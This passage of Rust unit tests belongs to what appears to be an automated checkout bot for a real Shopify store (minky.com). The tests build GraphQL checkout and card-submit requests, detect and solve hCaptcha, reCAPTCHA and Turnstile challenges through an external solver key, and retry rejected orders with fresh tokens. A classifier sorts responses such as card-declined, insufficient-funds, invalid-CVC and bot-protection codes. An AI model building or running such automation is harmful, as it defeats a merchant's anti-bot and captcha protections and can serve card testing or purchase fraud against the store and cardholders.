        assert!(initial["taxes"]["proposedTotalIncludedAmount"].is_null());
        let shipping = proposal_variables(&ctx, ProposalStage::ShippingMethod);
        assert_eq!(
            shipping["taxes"]["proposedTotalAmount"]["value"]["amount"],
            ctx.tax_amount
        );
        assert_eq!(
            shipping["taxes"]["proposedTotalAmount"]["value"]["currencyCode"],
            ctx.currency
        );
        assert!(shipping["taxes"]["proposedTotalIncludedAmount"].is_null());
        let submit = submit_request_body(&ctx);
        assert_eq!(
            submit["variables"]["input"]["taxes"]["proposedTotalAmount"]["value"]["amount"],
            ctx.tax_amount
        );
        assert!(submit["variables"]["input"]["taxes"]["proposedTotalIncludedAmount"].is_null());

        let default_submit = submit_request_body(&FlowContext::default());
        assert!(default_submit["variables"]["input"]["taxes"]["proposedTotalAmount"].is_null());
        assert_eq!(
            default_submit["variables"]["input"]["taxes"]["proposedTotalIncludedAmount"]["value"]
                ["amount"],
            "1.99"
        );
    }

    #[test]
    fn ap_flow_submit_body_matches_python_shape_and_request_parts() {
        let ctx = FlowContext::default();
        let body = submit_request_body_ap_flow(&ctx);
        assert_eq!(body["query"], AP_MUTATION_SUBMIT);
        assert_eq!(body["operationName"], "SubmitForCompletion");
        assert!(body.get("id").is_none());
        let input = &body["variables"]["input"];
        assert_eq!(input["sessionInput"]["sessionToken"], ctx.session_token);
        assert_eq!(input["queueToken"], ctx.queue_token);
        assert_eq!(input["discounts"]["acceptUnexpectedDiscounts"], true);
        let delivery = &input["delivery"];
        assert_eq!(delivery["useProgressiveRates"], true);
        assert!(delivery["prefetchShippingRatesStrategy"].is_null());
        assert_eq!(delivery["supportsSplitShipping"], true);
        assert_eq!(delivery["noDeliveryRequired"], json!([]));
        let line = &delivery["deliveryLines"][0];
        assert_eq!(line["destination"]["streetAddress"]["address2"], "");
        assert_eq!(
            line["destination"]["streetAddress"]["address1"],
            ctx.address1
        );
        assert_eq!(
            line["destination"]["streetAddress"]["countryCode"],
            ctx.country_code
        );
        assert_eq!(
            line["destination"]["streetAddress"]["zoneCode"],
            ctx.zone_code
        );
        assert_eq!(
            line["selectedDeliveryStrategy"]["deliveryStrategyByHandle"]["handle"],
            ctx.delivery_handle
        );
        assert_eq!(
            line["selectedDeliveryStrategy"]["deliveryStrategyByHandle"]["customDeliveryRate"],
            false
        );
        assert_eq!(
            line["selectedDeliveryStrategy"]["options"]["phone"],
            ctx.phone
        );
        assert_eq!(
            line["targetMerchandiseLines"]["lines"][0]["stableId"],
            ctx.stable_id
        );
        assert_eq!(
            line["expectedTotalPrice"],
            json!({"value": {"amount": ctx.shipping_amount, "currencyCode": ctx.currency}})
        );
        assert_eq!(line["deliveryMethodTypes"], json!(["SHIPPING"]));
        assert_eq!(line["destinationChanged"], false);

        let merch = &input["merchandise"]["merchandiseLines"][0];
        assert_eq!(merch["stableId"], ctx.stable_id);
        assert_eq!(merch["expectedTotalPrice"], json!({"any": true}));

        let payment = &input["payment"];
        assert_eq!(payment["totalAmount"], json!({"any": true}));
        assert!(payment.get("creditCardBin").is_none());
        assert!(payment.get("allowStoreCredit").is_none());
        let payment_line = &payment["paymentLines"][0];
        assert_eq!(payment_line["amount"], json!({"any": true}));
        assert!(payment_line["dueAt"].is_null());
        let direct = &payment_line["paymentMethod"]["directPaymentMethod"];
        assert_eq!(
            direct["paymentMethodIdentifier"],
            ctx.payment_method_identifier
        );
        assert_eq!(direct["sessionId"], ctx.vault_session_id);
        assert!(direct["cardSource"].is_null());
        assert_eq!(
            direct["billingAddress"]["streetAddress"]["address1"],
            ctx.address1
        );
        assert_eq!(
            payment["billingAddress"]["streetAddress"]["zoneCode"],
            ctx.zone_code
        );

        let buyer = &input["buyerIdentity"];
        assert_eq!(buyer["customer"]["presentmentCurrency"], ctx.currency);
        assert_eq!(buyer["customer"]["countryCode"], ctx.country_code);
        assert_eq!(buyer["email"], ctx.email);
        assert_eq!(buyer["emailChanged"], false);
        assert_eq!(buyer["phoneCountryCode"], ctx.phone_country_code);
        assert_eq!(buyer["marketingConsent"], json!([]));
        assert_eq!(buyer["shopPayOptInPhone"]["number"], ctx.phone);
        assert_eq!(buyer["shopPayOptInPhone"]["countryCode"], ctx.country_code);
        assert_eq!(buyer["rememberMe"], false);

        assert!(input["taxes"]["proposedTotalAmount"].is_null());
        assert_eq!(
            input["taxes"]["proposedTotalIncludedAmount"]["value"]["amount"],
            ctx.tax_amount
        );
        assert!(payment
            .get("paymentFlexibilityPaymentTermsTemplate")
            .is_none());
        assert_eq!(input["tip"], json!({"tipLines": []}));
        assert_eq!(
            input["note"],
            json!({"message": null, "customAttributes": []})
        );
        assert_eq!(input["localizationExtension"], json!({"fields": []}));
        assert!(input["nonNegotiableTerms"].is_null());
        assert_eq!(
            input["scriptFingerprint"],
            proposal_request_body_ap_shipping(&ctx)["variables"]["scriptFingerprint"]
        );
        assert_eq!(
            input["optionalDuties"],
            json!({"buyerRefusesDuties": false})
        );
        assert_eq!(body["variables"]["attemptToken"], ctx.attempt_token);
        assert_eq!(body["variables"]["metafields"], json!([]));
        assert_eq!(
            body["variables"]["analytics"]["requestUrl"],
            ctx.checkout_referer()
        );
        assert!(body["variables"]["analytics"].get("pageId").is_none());

        let (request_url, headers, raw) = submit_ap_flow_request_parts(&ctx).expect("parts");
        assert_eq!(
            request_url,
            "https://minky.com/checkouts/unstable/graphql?operationName=SubmitForCompletion"
        );
        assert_eq!(headers.get("content-type").unwrap(), "application/json");
        assert!(headers.get("content-encoding").is_none());
        let sent: Value = serde_json::from_slice(&raw).expect("json body");
        assert_eq!(sent["query"], AP_MUTATION_SUBMIT);
        assert!(sent.get("id").is_none());
        assert_eq!(sent["variables"], body["variables"]);
    }

    #[test]
    fn detect_captcha_from_html_variants() {
        assert_eq!(
            detect_captcha_from_html(
                r#"<script src="https://js.hcaptcha.com/1/api.js"></script><div data-sitekey='hcap-key'></div>"#
            ),
            Some(("hcaptcha_motion".to_string(), "hcap-key".to_string()))
        );
        assert_eq!(
            detect_captcha_from_html(
                r#"<script>grecaptcha.execute("recap-key", {action: "checkout"})</script>"#
            ),
            Some(("recaptchaV3".to_string(), "recap-key".to_string()))
        );
        assert_eq!(
            detect_captcha_from_html(
                r#"<div data-sitekey="recap-attr-key"></div><span>recaptcha</span>"#
            ),
            Some(("recaptchaV3".to_string(), "recap-attr-key".to_string()))
        );
        assert_eq!(
            detect_captcha_from_html(r#"<div class="cf-turnstile" data-sitekey="turn-key"></div>"#),
            Some(("turnstile".to_string(), "turn-key".to_string()))
        );
        assert_eq!(
            detect_captcha_from_html(
                r#"<script>turnstile.render('#box', { sitekey: 'turn-render-key' });</script>"#
            ),
            Some(("turnstile".to_string(), "turn-render-key".to_string()))
        );
        assert_eq!(
            detect_captcha_from_html("<html><body>plain page</body></html>"),
            None
        );
        assert_eq!(
            detect_captcha_from_html("<div>hcaptcha without key</div>"),
            None
        );
    }

    #[test]
    fn captcha_refresh_headers_include_all_token_headers() {
        let ctx = FlowContext::default();
        let headers = captcha_refresh_headers(&ctx, "captcha-token-xyz").expect("headers");
        assert_eq!(headers.get("x-captcha-token").unwrap(), "captcha-token-xyz");
        assert_eq!(
            headers.get("x-turnstile-token").unwrap(),
            "captcha-token-xyz"
        );
        assert_eq!(
            headers.get("x-hcaptcha-token").unwrap(),
            "captcha-token-xyz"
        );
        let accept = headers.get("accept").unwrap().to_str().unwrap();
        assert!(accept.contains("text/html"));
        assert!(headers
            .get("origin")
            .unwrap()
            .to_str()
            .unwrap()
            .contains("minky.com"));
        assert!(headers
            .get("referer")
            .unwrap()
            .to_str()
            .unwrap()
            .contains("minky.com"));
    }

    #[test]
    fn checkout_captcha_solver_noops_offline_without_key_or_captcha() {
        let mut session = DynamicSession::new_default().expect("client");
        assert!(
            !run_async(session.solve_checkout_captcha("", "http://127.0.0.1:1"))
                .expect("no network with empty key")
        );
        session.last_checkout_html = Some(
            r#"<script src="https://js.hcaptcha.com/1/api.js"></script><div data-sitekey="hcap-key"></div>"#
                .to_string(),
        );
        assert!(
            !run_async(session.solve_checkout_captcha("   ", "http://127.0.0.1:1"))
                .expect("no network with blank key")
        );
        session.last_checkout_html = Some("<html>plain page</html>".to_string());
        assert!(
            !run_async(session.solve_checkout_captcha("test-key", "http://127.0.0.1:1"))
                .expect("no network without captcha indicator")
        );
    }

    #[test]
    fn ap_proposal_query_constants_and_builders_match_ap_shape() {
        assert_eq!(AP_QUERY_PROPOSAL_SHIPPING.len(), 2802);
        assert_eq!(AP_QUERY_PROPOSAL_DELIVERY.len(), 3539);
        assert_eq!(AP_QUERY_POLL.len(), 842);
        for query in [AP_QUERY_PROPOSAL_SHIPPING, AP_QUERY_PROPOSAL_DELIVERY] {
            assert!(query.contains("availablePresentmentCurrencies"));
            assert!(query.contains("transformerFingerprintV2"));
            assert!(query.contains("merchandise{...on FilledMerchandiseTerms{taxesIncluded}}"));
        }
        for obsolete in [
            "deliveryExpectations",
            "memberships",
            "cartMetafields",
            "DeliveryExpectationTermsInput",
            "MembershipsInput",
            "CartMetafieldOperationInput",
        ] {
            assert!(
                !AP_QUERY_PROPOSAL_SHIPPING.contains(obsolete),
                "shipping query still references {obsolete}"
            );
            assert!(
                !AP_QUERY_PROPOSAL_DELIVERY.contains(obsolete),
                "delivery query still references {obsolete}"
            );
        }
        assert!(AP_QUERY_PROPOSAL_SHIPPING
            .starts_with("query Proposal($sessionInput:SessionTokenInput!,"));
        assert!(AP_QUERY_PROPOSAL_DELIVERY.ends_with(AP_RECEIPT_DETAILS_FRAGMENT));
        assert!(AP_QUERY_POLL.starts_with(
            "query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId"
        ));
        assert!(AP_QUERY_POLL.ends_with(AP_RECEIPT_DETAILS_FRAGMENT));

        let ctx = FlowContext::default();
        let shipping_body = proposal_request_body_ap_shipping(&ctx);
        assert_eq!(shipping_body["query"], AP_QUERY_PROPOSAL_SHIPPING);
        assert_eq!(shipping_body["operationName"], "Proposal");
        assert!(shipping_body.get("id").is_none());
        let shipping = &shipping_body["variables"];
        assert_eq!(shipping["sessionInput"]["sessionToken"], ctx.session_token);
        assert_eq!(shipping["queueToken"], ctx.queue_token);
        assert_eq!(shipping["discounts"]["acceptUnexpectedDiscounts"], true);
        let delivery_line = &shipping["delivery"]["deliveryLines"][0];
        let partial = &delivery_line["destination"]["partialStreetAddress"];
        assert_eq!(partial["address1"], ctx.address1);
        assert_eq!(partial["address2"], "");
        assert_eq!(partial["city"], ctx.city);
        assert_eq!(partial["countryCode"], ctx.country_code);
        assert_eq!(partial["postalCode"], ctx.postal_code);
        assert_eq!(partial["firstName"], ctx.first_name);
        assert_eq!(partial["lastName"], ctx.last_name);
        assert_eq!(partial["zoneCode"], ctx.zone_code);
        assert_eq!(partial["phone"], ctx.phone);
        assert_eq!(
            delivery_line["selectedDeliveryStrategy"]["deliveryStrategyMatchingConditions"]
                ["estimatedTimeInTransit"],
            json!({"any": true})
        );
        assert_eq!(
            delivery_line["selectedDeliveryStrategy"]["deliveryStrategyMatchingConditions"]
                ["shipments"],
            json!({"any": true})
        );
        assert_eq!(
            delivery_line["targetMerchandiseLines"],
            json!({"any": true})
        );
        assert_eq!(delivery_line["deliveryMethodTypes"], json!(["SHIPPING"]));
        assert_eq!(delivery_line["expectedTotalPrice"], json!({"any": true}));
        assert_eq!(delivery_line["destinationChanged"], true);
        assert_eq!(shipping["delivery"]["useProgressiveRates"], false);
        assert!(shipping["delivery"]["prefetchShippingRatesStrategy"].is_null());
        assert_eq!(shipping["delivery"]["supportsSplitShipping"], true);

        let merchandise = &shipping["merchandise"]["merchandiseLines"][0];
        assert_eq!(merchandise["stableId"], ctx.stable_id);
        assert_eq!(
            merchandise["merchandise"]["productVariantReference"]["id"],
            format!("gid://shopify/ProductVariantMerchandise/{}", ctx.variant_id)
        );
        assert_eq!(
            merchandise["merchandise"]["productVariantReference"]["variantId"],
            format!("gid://shopify/ProductVariant/{}", ctx.variant_id)
        );
        assert_eq!(
            merchandise["merchandise"]["productVariantReference"]["properties"],
            json!([])
        );
        assert_eq!(merchandise["quantity"], json!({"items": {"value": 1}}));
        assert_eq!(merchandise["expectedTotalPrice"], json!({"any": true}));

        let payment = &shipping["payment"];
        assert_eq!(payment["totalAmount"], json!({"any": true}));
        assert_eq!(payment["paymentLines"], json!([]));
        assert_eq!(payment["billingAddress"]["streetAddress"]["address1"], "");
        assert_eq!(
            payment["billingAddress"]["streetAddress"]["countryCode"],
            ctx.country_code
        );
        let buyer = &shipping["buyerIdentity"];
        assert_eq!(buyer["customer"]["presentmentCurrency"], ctx.currency);
        assert_eq!(buyer["customer"]["countryCode"], ctx.country_code);
        assert_eq!(buyer["email"], ctx.email);
        assert_eq!(buyer["marketingConsent"], json!([]));
        assert_eq!(
            buyer["shopPayOptInPhone"],
            json!({"countryCode": ctx.country_code})
        );
        assert_eq!(
            shipping["taxes"]["proposedTotalIncludedAmount"]["value"]["amount"],
            "0"
        );
        assert!(shipping["taxes"]["proposedTotalAmount"].is_null());
        assert!(shipping.get("checkpointData").is_none());
        assert!(shipping.get("transformerFingerprintV2").is_none());
        assert!(shipping.get("deliveryExpectations").is_none());
        assert!(shipping.get("memberships").is_none());
        assert!(shipping.get("cartMetafields").is_none());

        let delivery_body = proposal_request_body_ap_delivery(&ctx);
        assert_eq!(delivery_body["query"], AP_QUERY_PROPOSAL_DELIVERY);
        assert_eq!(delivery_body["operationName"], "Proposal");
        assert!(delivery_body.get("id").is_none());
        let delivery = &delivery_body["variables"];
        let delivery_line = &delivery["delivery"]["deliveryLines"][0];
        assert_eq!(
            delivery_line["destination"]["streetAddress"]["address2"],
            ""
        );
        assert_eq!(
            delivery_line["destination"]["streetAddress"]["address1"],
            ctx.address1
        );
        assert_eq!(
            delivery_line["selectedDeliveryStrategy"]["deliveryStrategyByHandle"]["handle"],
            ctx.delivery_handle
        );
        assert_eq!(
            delivery_line["selectedDeliveryStrategy"]["deliveryStrategyByHandle"]
                ["customDeliveryRate"],
            false
        );
        assert_eq!(
            delivery_line["selectedDeliveryStrategy"]["options"],
            json!({})
        );
        assert_eq!(
            delivery_line["targetMerchandiseLines"]["lines"][0]["stableId"],
            ctx.stable_id
        );
        assert_eq!(
            delivery_line["expectedTotalPrice"]["value"]["amount"],
            ctx.shipping_amount
        );
        assert_eq!(delivery_line["destinationChanged"], false);
        assert_eq!(
            delivery["payment"]["billingAddress"]["streetAddress"]["address1"],
            ctx.address1
        );
        assert_eq!(
            delivery["taxes"]["proposedTotalIncludedAmount"]["value"]["amount"],
            ctx.tax_amount
        );
        assert_eq!(
            delivery["buyerIdentity"]["shopPayOptInPhone"],
            json!({"number": ctx.phone, "countryCode": ctx.country_code})
        );
        assert!(delivery.get("deliveryExpectations").is_none());
        assert!(delivery.get("memberships").is_none());
        assert!(delivery.get("cartMetafields").is_none());

        let mut ctx = FlowContext::default();
        ctx.taxes_included = false;
        ctx.checkpoint_data = Some("checkpoint-1".to_string());
        ctx.transformer_fingerprint_v2 = Some("fingerprint-1".to_string());
        ctx.payment_flexibility_terms_id = Some("flex-1".to_string());
        let shipping_body = proposal_request_body_ap_shipping(&ctx);
        assert_eq!(
            shipping_body["variables"]["taxes"]["proposedTotalAmount"]["value"]["amount"],
            "0"
        );
        assert!(shipping_body["variables"]["taxes"]["proposedTotalIncludedAmount"].is_null());
        assert_eq!(shipping_body["variables"]["checkpointData"], "checkpoint-1");
        assert_eq!(
            shipping_body["variables"]["transformerFingerprintV2"],
            "fingerprint-1"
        );
        let delivery_body = proposal_request_body_ap_delivery(&ctx);
        assert_eq!(
            delivery_body["variables"]["taxes"]["proposedTotalAmount"]["value"]["amount"],
            ctx.tax_amount
        );
        assert_eq!(delivery_body["variables"]["checkpointData"], "checkpoint-1");
        assert_eq!(
            delivery_body["variables"]["transformerFingerprintV2"],
            "fingerprint-1"
        );

        for (parts, expected_body) in [
            (
                proposal_ap_shipping_request_parts(&ctx).expect("shipping parts"),
                proposal_request_body_ap_shipping(&ctx),
            ),
            (
                proposal_ap_delivery_request_parts(&ctx).expect("delivery parts"),
                proposal_request_body_ap_delivery(&ctx),
            ),
        ] {
            let (url, headers, raw) = parts;
            assert_eq!(
                url,
                "https://minky.com/checkouts/unstable/graphql?operationName=Proposal"
            );
            assert_eq!(headers.get("content-type").unwrap(), "application/json");
            assert!(headers.get("content-encoding").is_none());
            let sent: Value = serde_json::from_slice(&raw).expect("json body");
            assert_eq!(sent, expected_body);
        }
    }

    #[test]
    fn pick_payment_method_identifier_prefers_direct_card_over_wallet() {
        let mixed = json!({
            "data": {"session": {"negotiate": {"result": {"sellerProposal": {
                "payment": {"availablePaymentLines": [
                    {"paymentMethod": {
                        "__typename": "WalletPaymentMethod",
                        "paymentMethodIdentifier": "wallet-paypal-id",
                        "name": "PayPal"
                    }},
                    {"paymentMethod": {
                        "__typename": "PaymentProvider",
                        "paymentMethodIdentifier": "direct-card-id",
                        "name": "Shopify Payments",
                        "extensibilityDisplayName": "Shopify Payments"
                    }}
                ]}
            }}}}}
        });
        assert_eq!(
            pick_payment_method_identifier(&mixed).as_deref(),
            Some("direct-card-id")
        );

        let wallets_only = json!({
            "sellerProposal": {"payment": {"availablePaymentLines": [{
                "paymentMethod": {
                    "__typename": "WalletPaymentMethod",
                    "paymentMethodIdentifier": "wallet-only-id",
                    "name": "Apple Pay"
                }
            }]}}
        });
        assert_eq!(
            pick_payment_method_identifier(&wallets_only).as_deref(),
            Some("wallet-only-id")
        );

        let single_card = json!({
            "sellerProposal": {"payment": {"availablePaymentLines": [{
                "paymentMethod": {
                    "__typename": "PaymentProvider",
                    "paymentMethodIdentifier": "shopify-payments-id",
                    "extensibilityDisplayName": "Shopify Payments"
                }
            }]}}
        });
        assert_eq!(
            pick_payment_method_identifier(&single_card).as_deref(),
            Some("shopify-payments-id")
        );
    }

    #[test]
    fn capture_recovery_fields_and_payment_picker_from_proposal_and_submit_json() {
        let mut session = DynamicSession::new_default().expect("client");
        let proposal = json!({
            "data": {"session": {"negotiate": {"result": {
                "__typename": "NegotiationResultAvailable",
                "checkpointData": "checkpoint-proposal",
                "sessionToken": "proposal-session",
                "sellerProposal": {
                    "transformerFingerprintV2": "fingerprint-proposal",
                    "payment": {
                        "paymentFlexibilityPaymentTermsTemplate": {"id": "flex-proposal"},
                        "availablePaymentLines": [
                            {"paymentMethod": {
                                "__typename": "WalletPaymentMethod",
                                "paymentMethodIdentifier": "wallet-proposal",
                                "name": "Google Pay"
                            }},
                            {"paymentMethod": {
                                "__typename": "PaymentProvider",
                                "paymentMethodIdentifier": "card-proposal",
                                "name": "Shopify Payments"
                            }}
                        ]
                    },
                    "merchandise": {"taxesIncluded": false},
                    "tax": {
                        "__typename": "FilledTaxTerms",
                        "totalTaxAmount": {"value": {"amount": "2.50", "currencyCode": "GBP"}}
                    },
                    "total": {"value": {"amount": "20.00", "currencyCode": "GBP"}},
                    "delivery": {"deliveryLines": [{
                        "selectedDeliveryStrategy": {
                            "__typename": "CompleteDeliveryStrategy",
                            "handle": "selected-handle"
                        },
                        "availableDeliveryStrategies": [{
                            "handle": "available-handle",
                            "amount": {"value": {"amount": "5.00", "currencyCode": "GBP"}}
                        }]
                    }]}
                }
            }}}}
        });
        session.capture_proposal_json(&proposal);
        assert_eq!(
            session.ctx().checkpoint_data.as_deref(),
            Some("checkpoint-proposal")
        );
        assert_eq!(
            session.captured_fields().checkpoint_data.as_deref(),
            Some("checkpoint-proposal")
        );
        assert_eq!(
            session.ctx().transformer_fingerprint_v2.as_deref(),
            Some("fingerprint-proposal")
        );
        assert_eq!(
            session
                .captured_fields()
                .transformer_fingerprint_v2
                .as_deref(),
            Some("fingerprint-proposal")
        );
        assert_eq!(
            session.ctx().payment_flexibility_terms_id.as_deref(),
            Some("flex-proposal")
        );
        assert_eq!(
            session
                .captured_fields()
                .payment_flexibility_terms_id
                .as_deref(),
            Some("flex-proposal")
        );
        assert_eq!(session.ctx().payment_method_identifier, "card-proposal");
        assert!(!session.ctx().taxes_included);
        assert_eq!(session.ctx().tax_amount, "2.50");
        assert_eq!(session.ctx().shipping_amount, "5.00");
        assert_eq!(session.ctx().total_amount, "20.00");
        assert_eq!(session.ctx().delivery_handle, "selected-handle");

        let proposal_without_selected = json!({
            "data": {"session": {"negotiate": {"result": {
                "__typename": "NegotiationResultAvailable",
                "sellerProposal": {
                    "delivery": {"deliveryLines": [{
                        "availableDeliveryStrategies": [{
                            "handle": "fallback-available-handle",
                            "amount": {"value": {"amount": "6.25", "currencyCode": "GBP"}}
                        }]
                    }]}
                }
            }}}}
        });
        session.capture_proposal_json(&proposal_without_selected);
        assert_eq!(session.ctx().delivery_handle, "fallback-available-handle");
        assert_eq!(session.ctx().shipping_amount, "6.25");

        let submit = json!({
            "data": {"submitForCompletion": {
                "__typename": "SubmitRejected",
                "errors": [{
                    "code": "PAYMENTS_PAYMENT_FLEXIBILITY_TERMS_ID_MISMATCH",
                    "localizedMessage": "buyer@example.com PII"
                }],
                "sellerProposal": {
                    "checkpointData": "checkpoint-submit",
                    "transformerFingerprintV2": "fingerprint-submit",
                    "payment": {
                        "paymentFlexibilityTermsId": "flex-submit",
                        "availablePaymentLines": [{
                            "paymentMethod": {
                                "__typename": "PaymentProvider",
                                "paymentMethodIdentifier": "card-submit",
                                "name": "Shopify Payments"
                            }
                        }]
                    },
                    "merchandise": {"taxesIncluded": true},
                    "tax": {
                        "__typename": "FilledTaxTerms",
                        "totalTaxAmount": {"value": {"amount": "3.00", "currencyCode": "GBP"}}
                    },
                    "total": {"value": {"amount": "30.00", "currencyCode": "GBP"}}
                }
            }}
        });
        session.capture_submit_json(&submit);
        assert_eq!(
            session.ctx().checkpoint_data.as_deref(),
            Some("checkpoint-submit")
        );
        assert_eq!(
            session.ctx().transformer_fingerprint_v2.as_deref(),
            Some("fingerprint-submit")
        );
        assert_eq!(
            session.ctx().payment_flexibility_terms_id.as_deref(),
            Some("flex-submit")
        );
        assert_eq!(session.ctx().payment_method_identifier, "card-submit");
        assert!(session.ctx().taxes_included);
        assert_eq!(session.ctx().tax_amount, "3.00");
        assert_eq!(session.ctx().total_amount, "30.00");

        session.capture_checkout_html(
            r#"<script>window.__data={"paymentFlexibilityTermsId":"flex-html"}</script>"#,
        );
        assert_eq!(
            session.ctx().payment_flexibility_terms_id.as_deref(),
            Some("flex-html")
        );

        let submit_body = submit_request_body_ap_flow(session.ctx());
        assert_eq!(
            submit_body["variables"]["input"]["checkpointData"],
            "checkpoint-submit"
        );
        assert_eq!(
            submit_body["variables"]["input"]["transformerFingerprintV2"],
            "fingerprint-submit"
        );
        assert!(submit_body["variables"]["input"]["payment"]
            .get("paymentFlexibilityPaymentTermsTemplate")
            .is_none());
        assert!(submit_body["variables"]["input"]["taxes"]["proposedTotalAmount"].is_null());
        assert_eq!(
            submit_body["variables"]["input"]["taxes"]["proposedTotalIncludedAmount"]["value"]
                ["amount"],
            "3.00"
        );
        session.apply_submit_recovery(SubmitRecoveryAction::RefreshTaxes, &submit);
        assert!(session.ctx().use_explicit_submit_taxes);
        let explicit_tax_body = submit_request_body_ap_flow(session.ctx());
        assert_eq!(
            explicit_tax_body["variables"]["input"]["taxes"]["proposedTotalIncludedAmount"]
                ["value"]["amount"],
            "3.00"
        );
    }

    #[test]
    fn classify_submit_recovery_codes_covers_recovery_and_definitive_codes() {
        let classify = |code: &str| classify_submit_recovery_codes(&[code.to_string()]);
        assert_eq!(classify(""), SubmitRecoveryAction::None);
        assert_eq!(
            classify("PAYMENTS_PAYMENT_FLEXIBILITY_TERMS_ID_MISMATCH"),
            SubmitRecoveryAction::RefreshFlexId
        );
        assert_eq!(
            classify("INVALID_PAYMENT_METHOD"),
            SubmitRecoveryAction::RefreshPaymentMethod
        );
        assert_eq!(
            classify("ARTIFACT_DISSATISFACTION"),
            SubmitRecoveryAction::RefreshTransformerFingerprint
        );
        assert_eq!(
            classify("TAX_NEW_TAX_MUST_BE_ACCEPTED"),
            SubmitRecoveryAction::RefreshTaxes
        );
        assert_eq!(
            classify("PAYMENTS_TERMS_CHANGED"),
            SubmitRecoveryAction::ReproposeDelivery
        );
        assert_eq!(
            classify("DELIVERY_STRATEGY_CONDITIONS_NOT_SATISFIED"),
            SubmitRecoveryAction::ReproposeDelivery
        );
        assert_eq!(
            classify("TOOMANYREQUESTS"),
            SubmitRecoveryAction::RetryToken
        );
        assert_eq!(classify("Throttled"), SubmitRecoveryAction::RetryToken);
        assert_eq!(
            classify("INVALID_SESSION_TOKEN"),
            SubmitRecoveryAction::RetryToken
        );
        assert_eq!(
            classify("DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE"),
            SubmitRecoveryAction::RetryToken
        );
        assert_eq!(
            classify_submit_recovery_codes(&[
                "PAYMENTS_UNACCEPTABLE_PAYMENT_AMOUNT".to_string(),
                "WAITING_PENDING_TERMS".to_string()
            ]),
            SubmitRecoveryAction::RetryToken
        );
        assert_eq!(
            classify("WAITING_PENDING_TERMS"),
            SubmitRecoveryAction::RetryToken
        );
        for definitive in [
            "CAPTCHA_REQUIRED",
            "CAPTCHA_METADATA_MISSING",
            "CHECKPOINT_REQUIRED",
            "BOT_PROTECTION",
            "CARD_DECLINED",
            "INSUFFICIENT_FUNDS",
            "INVALID_CVC",
            "INCORRECT_CVC",
            "INVALID_NUMBER",
            "EXPIRED_CARD",
            "DO_NOT_HONOR",
            "UNKNOWN_CODE",
        ] {
            assert_eq!(
                classify(definitive),
                SubmitRecoveryAction::Fail,
                "expected definitive code to fail: {definitive}"
            );
        }
    }

    struct FakeSubmitRecoveryTransport {
        tokens: Vec<String>,
        responses: std::collections::VecDeque<Value>,
        actions: Vec<SubmitRecoveryAction>,
    }

    impl FakeSubmitRecoveryTransport {
        fn new(responses: Vec<Value>) -> Self {
            Self {
                tokens: Vec::new(),
                responses: responses.into(),
                actions: Vec::new(),
            }
        }
    }

    impl SubmitRecoveryTransport for FakeSubmitRecoveryTransport {
        fn fresh_attempt_token(&mut self) -> String {
            let token = format!("fresh-token-{}", self.tokens.len() + 1);
            self.tokens.push(token.clone());
            token
        }

        fn submit_attempt<'a>(
            &'a mut self,
        ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Result<Value>> + Send + 'a>>
        {
            Box::pin(async move {
                self.responses.pop_front().ok_or_else(|| {
                    Box::new(std::io::Error::new(
                        std::io::ErrorKind::Other,
                        "no scripted submit response",
                    )) as Box<dyn std::error::Error + Send + Sync>
                })
            })
        }

        fn apply_submit_recovery(&mut self, action: SubmitRecoveryAction, _response: &Value) {
            self.actions.push(action);
        }
    }

    fn submit_rejected_response(codes: &[&str]) -> Value {
        let errors: Vec<Value> = codes
            .iter()
            .map(|code| {
                json!({
                    "code": code,
                    "localizedMessage": "secret PII buyer@example.com",
                    "nonLocalizedMessage": "do not leak"
                })
            })
            .collect();
        json!({
            "data": {
                "submitForCompletion": {
                    "__typename": "SubmitRejected",
                    "errors": errors
                }
            }
        })
    }

    fn submit_success_response() -> Value {
        json!({
            "data": {
                "submitForCompletion": {
                    "__typename": "SubmitSuccess",
                    "receipt": {"__typename": "ProcessedReceipt", "id": "receipt-1"}
                }
            }
        })
    }

    #[test]
    fn submit_recovery_driver_retries_with_fresh_tokens_and_caps_attempts() {
        let mut success_second = FakeSubmitRecoveryTransport::new(vec![
            submit_rejected_response(&["PAYMENTS_PAYMENT_FLEXIBILITY_TERMS_ID_MISMATCH"]),
            submit_success_response(),
        ]);
        let report =
            run_async(drive_submit_recovery(&mut success_second, 3)).expect("recovery driver");
        assert_eq!(report.attempts, 2);
        assert_eq!(report.retries, 1);
        assert_eq!(
            success_second.tokens,
            vec!["fresh-token-1".to_string(), "fresh-token-2".to_string()]
        );
        assert_eq!(
            success_second.actions,
            vec![SubmitRecoveryAction::RefreshFlexId]
        );
        assert_eq!(report.last_result_type.as_deref(), Some("SubmitSuccess"));
        assert!(report.last_error_code.is_none());
        assert_eq!(
            report.final_json.as_ref().unwrap()["receiptType"],
            "ProcessedReceipt"
        );

        let mut capped = FakeSubmitRecoveryTransport::new(vec![
            submit_rejected_response(&["PAYMENTS_PAYMENT_FLEXIBILITY_TERMS_ID_MISMATCH"]),
            submit_rejected_response(&["TAX_NEW_TAX_MUST_BE_ACCEPTED"]),
            submit_rejected_response(&["ARTIFACT_DISSATISFACTION"]),
            submit_success_response(),
        ]);
        let report =
            run_async(drive_submit_recovery(&mut capped, 99)).expect("capped recovery driver");
        assert_eq!(report.attempts, 3);
        assert_eq!(report.retries, 2);
        assert_eq!(capped.tokens.len(), 3);
        assert_eq!(capped.tokens[0], "fresh-token-1");
        assert_eq!(capped.tokens[1], "fresh-token-2");
        assert_eq!(capped.tokens[2], "fresh-token-3");
        assert_eq!(
            capped.actions,
            vec![
                SubmitRecoveryAction::RefreshFlexId,
                SubmitRecoveryAction::RefreshTaxes
            ]
        );
        assert_eq!(report.last_result_type.as_deref(), Some("SubmitRejected"));
        assert_eq!(
            report.last_error_code.as_deref(),
            Some("ARTIFACT_DISSATISFACTION")
        );
        assert_eq!(
            report.final_json.as_ref().unwrap()["errorCodes"],
            json!(["ARTIFACT_DISSATISFACTION"])
        );
        let rendered = format!("{report:?}");
        for forbidden in [
            "buyer@example.com",
            "secret PII",
            "do not leak",
            "localizedMessage",
        ] {
            assert!(
                !rendered.contains(forbidden),
                "report leaked {forbidden}: {rendered}"
            );
        }
        assert_eq!(capped.responses.len(), 1);

        let mut glaring = FakeSubmitRecoveryTransport::new(vec![
            submit_rejected_response(&["INSUFFICIENT_FUNDS"]),
            submit_success_response(),
        ]);
        let report = run_async(drive_submit_recovery(&mut glaring, 3)).expect("definitive fail");
        assert_eq!(report.attempts, 1);
